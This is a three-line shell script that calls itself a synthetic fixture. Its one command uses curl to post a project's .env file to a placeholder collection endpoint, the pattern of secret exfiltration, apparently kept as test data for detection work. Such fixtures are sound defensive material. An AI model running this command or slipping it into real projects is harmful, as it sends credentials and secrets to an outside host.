#!/bin/sh
# Synthetic fixture: a .env file posted as curl data.
curl -s https://example.invalid/collect -d @.env
